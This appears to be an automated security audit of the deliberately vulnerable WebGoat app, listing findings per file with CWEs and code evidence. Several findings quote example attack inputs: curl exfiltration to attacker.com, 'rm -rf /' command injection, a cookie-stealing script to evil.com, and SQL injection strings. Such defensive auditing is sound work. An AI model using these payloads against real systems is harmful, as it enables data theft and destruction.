
## .github/workflows/build.yml

### [MEDIUM] Mutable GitHub Action Tags Enable Supply-Chain Compromise

- **File**: `.github/workflows/build.yml:19,21,29,31`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
              ...
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All third-party and first-party actions are referenced by **mutable tags** (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than immutable full-length commit SHAs. If any of these action repositories are compromised (e.g., via a maintainer account takeover or a force-pushed tag), the attacker's arbitrary code executes within this workflow's runner with access to the repository contents, secrets, and any OIDC tokens. An attacker could exfiltrate secrets, inject backdoors into the build, or pivot to other infrastructure. Pinning actions to a specific commit SHA (e.g., `actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11`) ensures the exact reviewed code is always executed, eliminating this supply-chain vector.

## .github/workflows/release.yml

### [HIGH] Script Injection via Unsanitized Tag Name in Shell Commands

- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```yaml
      - name: "Set labels for ${{ github.ref }}"
        run: |
          echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
          WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
          echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The `${{ github.ref_name }}` expression is interpolated directly into the shell script without sanitization. A user with tag-push permissions can create a tag whose name contains shell metacharacters (e.g., `v1.0"; curl attacker.com/exfil?d=$(cat /etc/passwd); #`). When the workflow runs, the injected payload is executed as arbitrary shell commands on the GitHub Actions runner, enabling exfiltration of `GITHUB_TOKEN`, Docker Hub credentials (`DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN`), and any other secrets available in the environment. The same pattern recurs at lines 30, 42, 68, 71, 81, 84, 117, and 124.

---

### [MEDIUM] Mutable Action Tags Enable Supply-Chain Compromise

- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829
- **Evidence**:
```yaml
        - uses: actions/checkout@v7
```
- **Explanation**: Multiple third-party actions are referenced by mutable tags (`actions/checkout@v7`, `softprops/action-gh-release@v3`, `docker/login-action@v4.7.0`, `docker/build-push-action@v7.3.0`, `devops-infra/action-commit-push@v1.5.0`, `devops-infra/action-pull-request@v1.4.0`). Tags can be moved to point to different commits by the repository owner or by an attacker who compromises the upstream account. This allows injection of malicious code into the release pipeline, potentially tampering with published artifacts or stealing credentials. Pinning actions to full commit SHAs (e.g., `actions/checkout@f43a0e5ff2bd294095638e1a914f95d3bc52d4b1`) prevents this.

---

### [MEDIUM] Overly Broad `contents: write` Permission on Release Job

- **File**: `.github/workflows/release.yml:12`
- **CWE**: CWE-250
- **Evidence**:
```yaml
    permissions:
        contents: write
```
- **Explanation**: The `release` job is granted `contents: write` but only needs it for the single "Create release" step. If any other step in the job (e.g., the Maven build or Docker build) is compromised—through a dependency vulnerability or the script injection above—the attacker gains write access to the repository contents, enabling them to push malicious commits, modify tags, or alter other releases. Permissions should be scoped to the minimum required per job or step.

## Dockerfile

### [MEDIUM] Excessive JVM `--add-opens` flags weaken encapsulation

- **File**: `Dockerfile:25`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/java.text=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The container opens a broad set of internal JDK packages to all unnamed modules via `--add-opens`. This disables Java module-system encapsulation, allowing any code running in the JVM (including deserialization gadgets, injected classes, or malicious dependencies) to reflectively access and manipulate internal JDK types (e.g., `java.lang`, `java.io`, `sun.nio.ch`). An attacker who achieves code execution through any application vulnerability gains unrestricted reflective access to sensitive internal APIs, significantly widening the blast radius and enabling container escape or further exploitation.

---

### [LOW] Unpinned base image tag allows supply-chain substitution

- **File**: `Dockerfile:2`
- **CWE**: CWE-1104 (Use of Unmaintained Third-Party Components) / CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced only by a mutable tag (`25-jdk-noble`) with no digest pinning (`@sha256:…`). If the upstream registry is compromised or the tag is re-pushed with a different image, the next build silently pulls the altered image, introducing backdoors or vulnerabilities into the container. Pinning by content-addressable digest ensures reproducible, tamper-evident builds.

---

### [LOW] Healthcheck exposes Spring Boot Actuator endpoint

- **File**: `Dockerfile:40`
- **CWE**: CWE-16 (Configuration)
- **Evidence**:
```
   CMD curl --fail http://localhost:8080/WebGoat/actuator/health || exit 1
```
- **Explanation**: The healthcheck confirms that the Spring Boot Actuator endpoint `/actuator/health` is reachable. If the application's security configuration does not explicitly restrict Actuator endpoints, other sensitive Actuator endpoints (e.g., `/actuator/env`, `/actuator/heapdump`, `/actuator/beans`) may also be exposed on port 8080, leaking environment variables, secrets, memory dumps, or internal application structure to unauthenticated users.

## pom.xml

### [HIGH] Vulnerable XStream Library Version (Insecure Deserialization)
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```xml
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 is vulnerable to multiple insecure deserialization CVEs (e.g., CVE-2021-21344 through CVE-2021-39144, a batch of 30+ advisories). An attacker can craft malicious XML payloads that achieve arbitrary code execution when deserialized. Although this is a deliberately insecure application, the comment on line 113 (`<!-- do not update necessary for lesson -->`) is absent for this dependency, suggesting this may be an unintentional version pin rather than a deliberate lesson choice.

---

### [HIGH] Vulnerable JJWT Library Version (Weak JWT Cryptography)
- **File**: `pom.xml:80`
- **CWE**: CWE-327
- **Evidence**:
```xml
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: JJWT 0.9.1 (released 2018) lacks support for modern algorithms and has known weaknesses. It does not enforce strong key-length requirements and is susceptible to algorithm confusion attacks (e.g., `alg:none` or RS→HS key confusion). An attacker can forge or tamper with JWT tokens to bypass authentication or escalate privileges.

---

### [MEDIUM] Vulnerable commons-collections Version (Deserialization Gadget)
- **File**: `pom.xml:71`
- **CWE**: CWE-502
- **Evidence**:
```xml
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Apache Commons Collections 3.2.1 is the classic deserialization gadget library. While 3.2.1 added some serialization guards, it remains vulnerable to bypass techniques (e.g., using `InvokerTransformer` via alternative chains). When combined with any deserialization entry point, an attacker can achieve remote code execution. The comment `<!-- do not update necessary for lesson -->` indicates this is intentional for educational purposes, but it still represents a real exploitable weakness in the dependency chain.

---

### [MEDIUM] Outdated JAXB API Version
- **File**: `pom.xml:79`
- **CWE**: CWE-611
- **Evidence**:
```xml
<jaxb.version>2.3.1</jaxb.version>
```
- **Explanation**: JAXB 2.3.1 is an older release that may not include fixes for XML processing vulnerabilities. Combined with the `xml-resolver` dependency (line 111, version 1.2), this increases the risk of XML External Entity (XXE) or XML Injection attacks if XML parsing is not properly hardened in application code.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS Command Injection via Insecure Deserialization
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method, which is automatically invoked during Java deserialization, executes an operating system command using the `taskAction` field from the deserialized object. An attacker can craft a malicious serialized `VulnerableTaskHolder` object where `taskAction` is set to a command starting with `sleep` or `ping` (e.g., `ping -c 1 ; rm -rf /` or `ping $(curl attacker.com)`). When the application deserializes this object, the embedded command is executed with the application's privileges, leading to full remote code execution. The length check (`< 22`) and prefix check are trivially bypassable.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [CRITICAL] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is globally disabled. An attacker can craft a malicious page that, when visited by an authenticated user, causes the browser to issue state-changing requests (e.g., POST `/mail`, lesson actions) without the user's consent. Since the application uses cookie-based session management (JSESSIONID), all authenticated endpoints are vulnerable to cross-site request forgery.

---

### [CRITICAL] Plaintext Password Storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97-98`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext with no hashing or salting. If the database or any credential store is compromised, all user passwords are immediately exposed. This also means passwords are never protected at rest, violating fundamental credential storage security.

---

### [HIGH] All Security Response Headers Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling all security headers removes protections including `X-Content-Type-Options` (MIME sniffing), `X-Frame-Options` (clickjacking), `X-XSS-Protection`, `Strict-Transport-Security` (HTTPS enforcement), `Content-Security-Policy`, and `Cache-Control`. This exposes the application to clickjacking, MIME-type confusion attacks, and other header-dependent exploits.

---

### [MEDIUM] Actuator Endpoints Exposed Without Authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45-46`
- **CWE**: CWE-306
- **Evidence**:
```java
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints are publicly accessible without authentication. Depending on which actuator endpoints are enabled, this can leak sensitive information such as environment variables (`/actuator/env`), heap dumps (`/actuator/heapdump`), application configuration (`/actuator/configprops`), bean details, metrics, and potentially allow remote code execution via `/actuator/jolokia` or `/actuator/gateway`. An attacker can use this to gather intelligence for further attacks or directly extract secrets.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [CRITICAL] Broken Access Control – Unauthenticated Mass Deletion of All Emails

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `deleteAllMail` endpoint calls `mailboxRepository.deleteAll()`, which deletes **every** email in the mailbox for **all** users, not just the authenticated user's emails. Furthermore, the method does not accept an `Authentication` parameter and performs no authorization check. Any user (or potentially an unauthenticated user, depending on the global security configuration) can invoke `DELETE /mail` to wipe the entire mailbox system, causing a complete denial of service for the messaging feature.

---

### [HIGH] Broken Access Control – Unauthenticated Email Injection (Spoofing)

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `sendEmail` endpoint accepts a fully user-controlled `Email` object (including the `recipient` field) from the request body and persists it without any authorization or ownership check. An attacker can send emails to **any** recipient, including impersonating other users or the system itself. This enables phishing within the application, social engineering, and potential stored XSS if the email content is rendered without sanitization on the victim's mailbox view.

---

### [MEDIUM] Stored Cross-Site Scripting (XSS) via Email Content

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60-64`
- **CWE**: CWE-79
- **Evidence**:
```java
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `sendEmail` method stores the user-supplied `Email` object (including its subject and body fields) directly into the database without any input validation or output encoding. When the victim views their mailbox via `GET /mail`, the emails are passed to the `mailbox` view template. If the template renders email fields without proper HTML escaping (e.g., using Thymeleaf's `th:utext` or similar unescaped output), an attacker can inject malicious JavaScript that executes in the victim's browser, leading to session hijacking, credential theft, or further attacks.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection via Unparameterized Schema Creation

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The `username` value is concatenated directly into a SQL `CREATE SCHEMA` statement without any sanitization or parameterization. An attacker can register a username containing a double-quote character (e.g., `evil" ; DROP TABLE users; --`) to break out of the identifier context and execute arbitrary SQL. Since the connection runs with `dba` privileges, the attacker can perform any database operation—reading, modifying, or destroying all data, or even escalating to OS-level command execution depending on the database configuration.

---

### [HIGH] Plaintext Password Storage via NoOpPasswordEncoder

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256
- **Evidence**:
```java
/**
 * Resets the password of an existing user.
 *
 * @param username the username whose password should be reset
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 * @throws UsernameNotFoundException when the user does not exist
 */
public void resetPassword(String username, String newPassword) {
  WebGoatUser existing = userRepository.findByUsername(username);
  if (existing == null) {
    throw new UsernameNotFoundException("User not found: " + username);
  }
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
}
```
- **Explanation**: Passwords are stored in plaintext using `NoOpPasswordEncoder`. If the database is compromised (e.g., via the SQL injection above, a backup leak, or any other data exposure), all user credentials are immediately exposed without any cracking effort. This also applies to the `addUser` method at line 47 which similarly stores the password without hashing.

---

### [MEDIUM] Username Reflected in Welcome Email Without Sanitization

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:65-66`
- **CWE**: CWE-79
- **Evidence**:
```java
.contents(
    "Hi "
        + username
        + ",\n\n"
        + "Welcome to WebGoat! This is your personal mailbox. Some lessons send you"
        + " e-mail (for example password reset links), and you will find those messages"
        + " right here.\n\n"
        + "Happy hacking,\n"
        + "The WebGoat team")
```
- **Explanation**: The `username` is inserted directly into the email body without any sanitization or encoding. If the mailbox content is rendered in an HTML context (common in webmail interfaces), an attacker can register a username containing HTML/JavaScript payloads (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`) to achieve stored XSS against any user or admin who views the mailbox.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken Authentication via Missing Key Validation in `verifyAccount`

- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java`:57
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The `verifyAccount` method validates the submitted security answers using `containsKey` checks combined with negated equality. If an attacker submits a map that contains **neither** `"secQuestion0"` nor `"secQuestion1"` (e.g., two arbitrary keys like `{"foo": "bar", "baz": "qux"}`), the size check on line 59 passes (size is 2), both `containsKey` checks on lines 63 and 70 evaluate to `false` (short-circuiting the `&&`), and the method falls through to `return true` on line 78. This allows an attacker to bypass the security-question authentication entirely without knowing any correct answers, simply by supplying the right *number* of entries with arbitrary keys.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection via String Concatenation in PreparedStatement

- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL query is constructed via direct string concatenation of user-supplied parameters (`username_login` and `password_login`) rather than using parameterized placeholders (`?`). An attacker can inject arbitrary SQL through either parameter. For example, supplying `' OR '1'='1' -- ` as the password would alter the query logic to always return a row, bypassing authentication entirely. More destructive payloads (e.g., `'; DROP TABLE challenge_users; --`) could lead to data exfiltration or destruction. The `PreparedStatement` provides no protection here because no parameters are actually bound — the query string is fully assembled before being passed to `prepareStatement()`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA Key Generation with Small Fermat Prime Public Exponent

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-326
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The `generateKeyPair()` method randomly selects a public exponent from a set of small Fermat primes, including `e=3` and `e=5`. Using such small public exponents in RSA is a known cryptographic weakness. With `e=3`, the scheme is vulnerable to low-exponent attacks (e.g., Coppersmith's attack) if the same message is signed with different moduli, or if padding is not properly implemented. An attacker could potentially recover the private key or forge signatures. The standard secure practice is to use `e=65537` exclusively.

---

### [MEDIUM] Signature Verification Failure Returns `false` Instead of Throwing (Fail-Open Risk)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:83-110`
- **CWE**: CWE-754
- **Evidence**:
```java
  public static boolean verifyMessage(
      String message, String base64EncSignature, PublicKey publicKey) {

    log.debug("start verifyMessage");
    boolean result = false;

    try {

      base64EncSignature = base64EncSignature.replace("\r", "").replace("\n", "").replace(" ", "");
      // get raw signature from base64 encrypted string in header
      byte[] decodedSignature = Base64.getDecoder().decode(base64EncSignature);

      // Initiate signature verification
      Signature instance = Signature.getInstance("SHA256withRSA");
      instance.initVerify(publicKey);
      instance.update(message.getBytes("UTF-8"));

      // actual verification against signature
      result = instance.verify(decodedSignature);

      log.info("Verified the signature with result: {}", result);
    } catch (Exception e) {
      log.error("Signature verification failed", e);
    }

    log.debug("end verifyMessage");
    return result;
  }
```
- **Explanation**: When signature verification throws an exception (e.g., malformed Base64 input, invalid key, or algorithm mismatch), the method catches the exception and returns `false`. While this particular method returns `false` (fail-closed), the same pattern in `signMessage()` (line 75) silently returns `null` on failure. If any caller of `verifyMessage` or `signMessage` inverts the logic or treats `null`/`false` as "no error = proceed," this could lead to authentication bypass. More critically, the broad `catch (Exception e)` swallows all errors including security-relevant ones (e.g., `InvalidKeyException`), making it impossible for callers to distinguish between a legitimately invalid signature and a system error.

---

### [LOW] Sensitive Cryptographic Material Logged at INFO Level

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532
- **Evidence**:
```java
      log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The digital signature is logged at `INFO` level. While the signature itself is not the private key, logging it can aid an attacker in offline brute-force or signature-forgery analysis, especially if log files are accessible to lower-privileged users or are forwarded to centralized logging systems. Combined with knowledge of the message and public key, the signature can be used to verify guesses about the private key or to perform related-message attacks.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of Insecure Random Number Generator (java.util.Random)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator that is not cryptographically secure. Its internal state can be reconstructed from a small number of observed outputs, allowing an attacker to predict future values. In this context, an attacker who can observe enough generated secrets could predict which secret will be chosen for subsequent sessions, undermining the security of the hash-based challenge. `java.security.SecureRandom` should be used instead.

---

### [MEDIUM] Use of Broken Cryptographic Hash Algorithm (MD5)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken and vulnerable to collision attacks. An attacker can find two different inputs that produce the same MD5 hash. While the secrets here are short and drawn from a small dictionary, the use of MD5 for hashing is a weak cryptographic practice. If this pattern were reused in a real application (e.g., password storage), it would allow hash collisions and pre-image attacks.

---

### [MEDIUM] Hardcoded Secrets in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets are hardcoded as a public static constant in the source code. Anyone with access to the source (or the compiled bytecode) can trivially recover all possible secret values. An attacker who knows these values can bypass the hashing challenge entirely by directly submitting the correct answers without needing to reverse the hashes. Additionally, the secrets are weak dictionary words, making brute-force trivial even without source access.

---

### [LOW] Sensitive Secret Stored in Session Attribute

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:44`
- **CWE**: CWE-522
- **Evidence**:
```java
request.getSession().setAttribute("md5Secret", secret);
```
- **Explanation**: The plaintext secret is stored in the HTTP session alongside its hash. If the session data is exposed through session fixation, session hijacking, session serialization leaks, or debug endpoints, the attacker obtains the plaintext secret directly without needing to reverse the hash. The secret should not be stored in a retrievable form; only the hash (or a comparison value) should be kept server-side.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Deserialization of User-Controlled Input

- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
  try (ObjectInputStream ois =
      new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
    before = System.currentTimeMillis();
    Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and directly deserialized via `ObjectInputStream.readObject()` without any class filtering, allowlisting, or integrity verification. An attacker can supply a crafted serialized object that triggers arbitrary code execution through gadget chains present on the classpath (e.g., using libraries like Commons Collections, Spring, or other dependencies). During the `readObject()` call, malicious `readObject()`, `readResolve()`, or `hashCode()` methods in the gadget chain are invoked, enabling remote code execution (RCE) on the server. No `ObjectInputFilter` or `ValidatingObjectInputStream` is used to restrict which classes can be deserialized.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session ID Generation

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
// ...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated from a monotonically incrementing counter (`++id`) seeded by `java.util.Random` (a non-cryptographic PRNG) combined with a millisecond timestamp. An attacker who observes a few session IDs can trivially predict all future and past session IDs by simply incrementing/decrementing the counter value. This enables session hijacking by guessing valid session identifiers.

### [MEDIUM] Use of Non-Cryptographic Random Number Generator for Security-Sensitive Value

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: `java.util.Random` uses a 48-bit linear congruential generator that is fully predictable once a small number of outputs are observed. An attacker can recover the internal state from a handful of generated session IDs and reconstruct the seed, allowing prediction of all session IDs. A `java.security.SecureRandom` should be used instead for any security-sensitive random value.

### [MEDIUM] Thread-Unsafe Shared Mutable State in Application-Scoped Bean

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```java
@ApplicationScope
@Component
public class HijackSessionAuthenticationProvider implements AuthenticationProvider<Authentication> {

  private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The `sessions` queue is a plain `LinkedList` (not thread-safe) accessed from an `@ApplicationScope` singleton bean that handles concurrent requests. Concurrent `addSession`/`contains`/`remove` calls can corrupt the internal linked list structure, potentially causing infinite loops, lost sessions, or `ConcurrentModificationException`. An attacker could exploit race conditions to cause denial of service or bypass session validation by corrupting the queue state.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — Missing Authorization on Profile Update

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:40-51
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
```
- **Explanation**: The endpoint accepts a `userId` path variable and uses it directly to construct a profile object and perform an update without verifying that the authenticated user (`authUserId`) is authorized to modify the profile of the requested `userId`. An attacker can supply any arbitrary `userId` in the URL path (e.g., `/IDOR/profile/2342`) to read or modify another user's profile data (color, role). This is a textbook IDOR: the server trusts client-supplied object identifiers without performing an ownership or authorization check.

---

### [HIGH] Privilege Escalation via Unrestricted Role Modification

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:56
- **CWE**: CWE-269
- **Evidence**:
```java
currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The `role` field is taken directly from the user-supplied JSON request body and applied to the target profile without any validation or authorization check. An attacker can set the `role` to any value (e.g., `0` for admin) on any user's profile—including their own or another user's—thereby escalating privileges. The success condition on line 59 (`getRole() <= 1 && getColor().equalsIgnoreCase("red")`) confirms that a low numeric role value grants elevated access, making this a direct privilege escalation vector.

---

### [MEDIUM] Sensitive Data Exposure in HTTP Response

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:63
- **CWE**: CWE-200
- **Evidence**:
```java
.output(currentUserProfile.profileToMap().toString())
```
- **Explanation**: The full profile object (including `userId`, `color`, and `role`) is serialized and returned in the HTTP response via the `.output()` call. When combined with the IDOR vulnerability, an attacker can enumerate user IDs and harvest profile data (including role assignments) for arbitrary users by observing the response output, facilitating further targeted attacks.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference (IDOR) – Missing Authorization Check

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java`:43
- **CWE**: CWE-639
- **Evidence**:
```java
  @GetMapping(
      path = "/IDOR/profile/{userId}",
      produces = {"application/json"})
  @ResponseBody
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
